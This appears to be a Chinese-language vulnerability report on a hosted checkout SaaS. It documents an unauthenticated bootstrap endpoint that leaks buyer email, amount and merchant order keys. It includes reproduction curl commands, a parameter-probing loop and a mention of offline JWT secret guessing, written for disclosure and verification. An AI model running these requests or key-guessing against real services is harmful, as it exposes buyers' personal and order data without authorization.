# Waffo Pancake 收银台 /api/checkout/bootstrap 零凭据读取会话全量数据

## 指纹
- Host: `pancake.waffo.ai`（Waffo 托管收银台 SaaS），响应头 `x-powered-by: Next.js`，
  `x-matched-path: /store/[storeSlug]/checkout/[sessionId]`，托管层（Vercel）。
- 商户站建单后返回的 `checkoutUrl` 形如：

  ```
  https://pancake.waffo.ai/store/<storeSlug>/checkout/cs_<uuid>#token=<JWT>
  ```

## 关键点
JWT 只存在于 URL **fragment**（`#` 之后）。浏览器与 HTTP 客户端都不会把 fragment 发往服务端，
因此服务端从未收到该 token；bootstrap 端点仅凭 URL 里的 `session=cs_<uuid>` 即返回全量会话 JSON。

## 步骤

### 0) 取得一个会话 id（零付款自建单）
```http
POST https://<merchant>/api/checkout HTTP/2
Content-Type: application/json
User-Agent: Mozilla/5.0

{"productId":45,"variantId":1,"email":"<自建邮箱>","quantity":1,"payMethod":"wechat"}
```
```json
201 {"id":850,"tradeNo":"GG20261111205054A55C7CD6","amount":"115.00","payMethod":"wechat",
     "checkoutUrl":"https://pancake.waffo.ai/store/<storeSlug>/checkout/cs_<uuid>#token=eyJhbGciOiJIUzI1NiJ9...."}
```
从 `checkoutUrl` 截取 `cs_<uuid>`，**丢弃 `#token=` 及其后内容**。

### 1) 核心请求（零 Cookie / 零 Authorization / 零 token）
```bash
curl -sS -k --noproxy '*' -m 25 \
  -H 'Accept: application/json' \
  'https://pancake.waffo.ai/api/checkout/bootstrap?slug=<storeSlug>&session=cs_<uuid>&env=prod'
```
期望响应（HTTP/2 200，`content-type: application/json`，示例 1353 字节）：
```json
{"sessionResult":{"data":{"checkoutSession":{
  "id":"cs_<uuid>",
  "storeId":"STO_<id>","storeName":"<STORE>","storeSlug":"<storeSlug>","environment":"prod",
  "productId":"PROD_<id>","productName":"<商品名>",
  "currency":"CNY",
  "priceInfo":{"amount":"115.00","taxCategory":"digital_goods"},
  "buyerEmail":"<买家邮箱>",
  "billingDetail":{"country":"CN","isBusiness":false},
  "successUrl":"https://<merchant>/order/<tradeNo>?paid=1",
  "metadata":"{\"tradeNo\":\"<tradeNo>\",\"paymentSequence\":\"1\",\"orderId\":\"850\"}",
  "language":"zh-Hans","allowPromotionCodes":false,"appliedDiscount":null
}},"status":200,"serverMs":304},"clientCountry":"FR","clientTerminal":"web"}
```

要点：`metadata.orderId` 是**商户侧自增 DB 主键**，与 `tradeNo` 一起构成
Waffo 托管会话 ↔ 商户订单库记录的跨系统关联键。

### 2) 收银台页面同样零 token 可开
```bash
curl -sS -k --noproxy '*' 'https://pancake.waffo.ai/store/<storeSlug>/checkout/cs_<uuid>'
# → HTTP/2 200, 35931 字节, x-powered-by: Next.js, x-matched-path: /store/[storeSlug]/checkout/[sessionId]
```

### 3) 反证 token 不是该端点入参（可选，4 个候选参数名逐一试）
```bash
for p in token access_token jwt sessionToken; do
  curl -sS -k --noproxy '*' -H 'Accept: application/json' \
    "https://pancake.waffo.ai/api/checkout/bootstrap?slug=<storeSlug>&session=cs_<uuid>&env=prod&$p=x" \
    -o "boot_$p.json" -w "$p %{http_code} %{size_download}\n"
done
```
判据：四种参数名全部 200 且 `boot_*.json` 内容与不带参版本完全一致 → token 与鉴权无关。

## 判据
1. `GET /api/checkout/bootstrap` 在不带任何 Cookie/Authorization 的情况下返回 **200 + application/json**；
2. 返回 JSON 中 `checkoutSession.buyerEmail`、`priceInfo.amount/currency`、`metadata.orderId/tradeNo`
   与步骤 0 建单响应逐字段一致；
3. 同一 session 的收银台 HTML 去掉 `#fragment` 后 200 可开。

三条同时成立才判定「零凭据返回会话全量数据」。

## 失败时的常见原因
- `session` 变量里误带了 `#token=...` 尾部 → URL 被截断，返回 404/空体；
- `slug` 与会话所属 store 不匹配 → 非 200 或空 `data`；
- 会话已过期或已支付 → 不再回全量数据（用**刚建**的会话复测）；
- 走了平台 mitm/记录代理，响应被改写 → 一律 `curl --noproxy '*'` / `requests(trust_env=False)`。

## 影响边界（不夸大）
- session 为 `cs_<UUIDv4>`，空间 2^122，**不可枚举**。本次未做「换成他人 session 的对照」，
  故「可读任意他人会话」未证明；已证明的是：**任何拿到 checkoutUrl 的人无需凭据即可读该会话**。
- 实际危害面：买家本人、订单分享链、Referer、浏览器历史、网关日志、客服工单截图
  → 泄露买家邮箱、应付金额/币种、商户内部自增主键 `orderId` 与 `tradeNo` 映射。
- 未发现金额可篡改证据：该 JWT payload 仅 `{jti, role, buyerIdentity, visitingStoreId, iat}`，
  不含 amount/currency/price；离线 103 候选密钥 × 3 派生 × 2 token = 618 次 HMAC-SHA256 全部未命中。

## 证伪条件
- 同一 bootstrap 端点在 session 缺失/错误（或换成他店 slug）时返回非 200 或鉴权错误体
  → 「零凭据返回会话全量数据」不成立；
- 某枚收银 JWT 的 payload 出现 amount/currency/price → 「令牌内无金额」不成立。